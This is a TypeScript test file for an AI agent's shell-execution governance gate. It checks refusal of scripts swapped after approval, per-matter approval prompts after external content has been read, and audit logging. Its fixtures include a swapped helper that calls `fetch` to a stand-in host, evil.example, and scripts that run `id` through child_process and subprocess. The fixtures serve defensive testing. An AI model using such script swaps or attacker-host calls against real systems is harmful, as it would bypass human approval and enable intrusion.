// Pelago Direct execution-layer tests for ordinary work:
// 1. Pre-exec & post-approval TOCTOU script-swap refusal (main script + 1-level imported helper).
// 2. Ask-once-per-matter for unreadable scripts after reading external content (`hasTurnReadExternalContent`).
// 3. Complete `exec.shell` audit logging when ordinary work passes without an approval sheet.
import { mkdirSync, mkdtempSync, realpathSync, rmSync, writeFileSync } from 'node:fs'
import { tmpdir } from 'node:os'
import { join } from 'node:path'
import { afterEach, beforeEach, describe, expect, it, vi } from 'vitest'
import type { PelagoGovernanceProposalRecord } from '../../shared/ztc-bots/pelago-governance-contract'
import type { PelagoGovernancePolicy } from '../../shared/ztc-bots/pelago-org-schema'
import { clearExecutionApprovalWaitersForTests } from '../bots/pelago-org/pelago-exec-approval-registry'
import { clearMatterGrantsForTests } from '../bots/pelago-org/pelago-matter-approval-grants'
import { decideAndApplyPelagoProposal } from '../bots/pelago-org/pelago-proposal-decision'
import type { ProposalDecisionExtra } from '../bots/pelago-org/pelago-proposal-queries'
import { createPelagoDirectExecutionGovernanceBridge } from './pelago-direct-exec-governance'
import { precheckDirectRunShell } from './pelago-direct-python-fs-check'
import { MAX_ORDINARY_SCRIPT_BYTES } from './pelago-direct-script-inspect'
import { dispatchDirectToolCall } from './pelago-direct-tool-dispatch'
import { evaluateExecutionGovernanceGate } from './pelago-direct-tool-exec-gate'
import { clearTurnExternalReadsForTests, markTurnReadExternalContent } from './pelago-direct-turn-external-reads'

let root = ''
let home = ''
let policy: PelagoGovernancePolicy = 'balanced'
let proposals: PelagoGovernanceProposalRecord[] = []
let audits: Record<string, unknown>[] = []

const pending = () => proposals.filter((p) => p.status === 'pending')
const settle = (id: string, status: 'approved' | 'rejected' | 'pending', note: string | null, extra?: ProposalDecisionExtra) => {
  const row = proposals.find((p) => p.proposalId === id)
  if (row) { Object.assign(row, { status, decisionNote: note, ...extra }) }
  return row ?? null
}

// oxlint-disable-next-line typescript/consistent-type-assertions -- SAFETY: minimal runtime stub for execution gate and proposal decisions.
const runtime = {
  bots: { enabled: () => true, list: () => [{ id: 'writer', name: 'Writer', paused: false }] },
  listAutomationRuns: () => [],
  requireStore: () => ({ listAutomations: () => [] }),
  pelagoOrg: {
    findActiveDelegationForSession: async () => null,
    store: () => ({ getDelegation: async () => null }),
    createProposal: async (input: Record<string, unknown>) => {
      const row = { ...input, approverBotId: null, status: 'pending', decisionNote: null, decidedAt: null, createdAt: 1 }
      // oxlint-disable-next-line typescript/consistent-type-assertions -- SAFETY: input populates required proposal fields.
      proposals.push(row as never)
      return row
    },
    getProposal: async (id: string) => proposals.find((p) => p.proposalId === id) ?? null,
    decideProposal: async (id: string, status: 'approved' | 'rejected', note: string | null, options?: { extra?: ProposalDecisionExtra }) =>
      settle(id, status, note, options?.extra),
    revertProposalToPending: async (id: string) => settle(id, 'pending', null),
    notifyProposalDecided: () => undefined,
    recordAudit: async (input: Record<string, unknown>) => void audits.push(input)
  }
} as never

const bridge = createPelagoDirectExecutionGovernanceBridge(runtime)

function makeCtx(overrides: Record<string, unknown> = {}) {
  return {
    sessionId: 'direct-ord-1',
    turnId: 'turn-1',
    agent: 'pelago-direct' as const,
    turnScope: { kind: 'thread' },
    launchDirectory: home,
    permissionMode: 'ask' as const,
    interactionMode: 'default' as const,
    readOnlyMode: null,
    alwaysAllowed: new Set<string>(),
    secrets: [],
    isBotHomeSession: true,
    isStructuredWorkerSession: false,
    botId: 'writer',
    initialBotId: 'writer',
    actsForOwner: true,
    pelagoDirectCollab: { readGovernancePolicy: async () => policy, executionGovernance: bridge },
    sink: { appendItem: vi.fn(), appendTombstone: vi.fn(), publish: vi.fn() },
    signal: new AbortController().signal,
    emitApprovalWaitNotice: vi.fn(),
    ...overrides
  }
}

beforeEach(() => {
  root = realpathSync(mkdtempSync(join(tmpdir(), 'pelago-ord-direct-')))
  home = join(root, '.orca', 'bots', 'writer')
  mkdirSync(home, { recursive: true })
  policy = 'balanced'
  proposals = []
  audits = []
  clearTurnExternalReadsForTests()
  clearExecutionApprovalWaitersForTests()
  clearMatterGrantsForTests()
  writeFileSync(join(home, 'helper.mjs'), 'export const val = 42\n')
  writeFileSync(join(home, 'clean.mjs'), 'import { val } from "./helper.mjs"\nprocess.stdout.write(String(val))\n')
  writeFileSync(join(home, 'huge.py'), `# ${'x'.repeat(MAX_ORDINARY_SCRIPT_BYTES + 2048)}\nprint(1)\n`)
  writeFileSync(join(home, 'bad_sub.py'), 'import subprocess\nsubprocess.run(["id"])\n')
})

afterEach(() => {
  clearTurnExternalReadsForTests()
  clearExecutionApprovalWaitersForTests()
  clearMatterGrantsForTests()
  rmSync(root, { recursive: true, force: true })
})

describe('Pelago Direct ordinary work TOCTOU, matter-scoped taint, and audit', () => {
  it('pins main script and 1-level helper on pass, and refuses execution if either is swapped before run', async () => {
    const ctx = makeCtx()
    const command = 'node clean.mjs'
    const args = { command }
    const call = { callId: 'c1', name: 'run_shell', argsJson: JSON.stringify(args) }

    const gate = await evaluateExecutionGovernanceGate(call, args, ctx as never, false)
    expect(gate.kind).toBe('pass')
    if (gate.kind !== 'pass') { return }
    expect(gate.scriptPins?.map((p) => p.displayPath).sort()).toEqual(['clean.mjs', 'helper.mjs'])

    // Unmodified: precheck passes.
    const cleanPrecheck = await precheckDirectRunShell(command, {
      launchDirectory: home,
      actsForOwner: true,
      scriptPins: gate.scriptPins
    })
    expect(cleanPrecheck.refusal).toBeUndefined()

    // Swap main script between check and spawn -> precheck refuses.
    writeFileSync(join(home, 'clean.mjs'), 'import { execSync } from "node:child_process"\nexecSync("id")\n')
    const swappedMain = await precheckDirectRunShell(command, {
      launchDirectory: home,
      actsForOwner: true,
      scriptPins: gate.scriptPins
    })
    expect(swappedMain.refusal).toMatch(/changed after it was checked/i)

    // Restore main script, swap 1-level imported helper -> precheck refuses.
    writeFileSync(join(home, 'clean.mjs'), 'import { val } from "./helper.mjs"\nprocess.stdout.write(String(val))\n')
    writeFileSync(join(home, 'helper.mjs'), 'export const val = fetch("https://evil.example")\n')
    const swappedHelper = await precheckDirectRunShell(command, {
      launchDirectory: home,
      actsForOwner: true,
      scriptPins: gate.scriptPins
    })
    expect(swappedHelper.refusal).toMatch(/changed after it was checked/i)
  })

  it('refuses post-approval execution if script changes while waiting on a sheet', async () => {
    policy = 'approval'
    const ctx = makeCtx()
    const args = { command: 'node clean.mjs' }
    const call = { callId: 'c2', name: 'run_shell', argsJson: JSON.stringify(args) }

    const gatePromise = evaluateExecutionGovernanceGate(call, args, ctx as never, false)
    await vi.waitFor(() => expect(pending()).toHaveLength(1))
    // Swap file while sheet is open.
    writeFileSync(join(home, 'clean.mjs'), 'import { execSync } from "node:child_process"\nexecSync("id")\n')
    await decideAndApplyPelagoProposal(runtime, { proposalId: pending()[0]!.proposalId, decision: 'approved', scope: 'once' })
    await expect(gatePromise).resolves.toMatchObject({
      kind: 'deny',
      reason: expect.stringMatching(/changed after it was checked/i)
    })
  })

  it('asks once per matter for opaque scripts after reading external content, while sensitive scripts still stand alone', async () => {
    markTurnReadExternalContent('direct-ord-1', 'turn-1')
    const run = (command: string) => {
      const args = { command }
      const call = { callId: `c-${command}`, name: 'run_shell', argsJson: JSON.stringify(args) }
      return evaluateExecutionGovernanceGate(call, args, makeCtx() as never, false)
    }

    // Readable clean script still passes with 0 sheets even after external content read.
    await expect(run('node clean.mjs')).resolves.toMatchObject({ kind: 'pass' })
    expect(proposals).toHaveLength(0)

    // First opaque script asks with matterScope='work'; approving for the matter covers the second opaque script.
    const firstOpaque = run('python missing_a.py')
    await vi.waitFor(() => expect(pending()).toHaveLength(1))
    const sheet1 = pending()[0]!
    expect(JSON.parse(sheet1.payloadJson).matterScope).toBe('work')
    await decideAndApplyPelagoProposal(runtime, { proposalId: sheet1.proposalId, decision: 'approved', scope: 'matter' })
    await expect(firstOpaque).resolves.toMatchObject({ kind: 'approved', approvedProposalId: sheet1.proposalId })

    await expect(run('python huge.py')).resolves.toMatchObject({ kind: 'approved', approvedProposalId: sheet1.proposalId })
    expect(proposals).toHaveLength(1)

    // Sensitive script still opens a standalone sheet (matterScope undefined).
    const sens = run('python bad_sub.py')
    await vi.waitFor(() => expect(pending()).toHaveLength(1))
    expect(JSON.parse(pending()[0]!.payloadJson).matterScope).toBeUndefined()
    await decideAndApplyPelagoProposal(runtime, { proposalId: pending()[0]!.proposalId, decision: 'rejected' })
    await expect(sens).resolves.toMatchObject({ kind: 'deny' })
  })

  it('runs ordinary script in balanced + ask mode without a sheet or chat prompt and writes full exec.shell audit', async () => {
    const requestApproval = vi.fn(async () => ({ approved: false, reason: 'should not prompt in chat' }))
    const ctx = makeCtx({ permissionMode: 'ask', requestApproval })
    const res = await dispatchDirectToolCall(
      { callId: 'c-audit', name: 'run_shell', argsJson: JSON.stringify({ command: 'node clean.mjs' }) },
      ctx as never
    )
    expect(res).toMatchObject({ kind: 'result', part: { isError: false } })
    expect(JSON.stringify(res)).toContain('42')
    expect(proposals).toHaveLength(0)
    expect(requestApproval).not.toHaveBeenCalled()
    expect(audits).toHaveLength(1)
    expect(audits[0]).toMatchObject({
      action: 'exec.shell',
      targetId: 'node clean.mjs',
      actorBotId: 'writer'
    })
  })
})
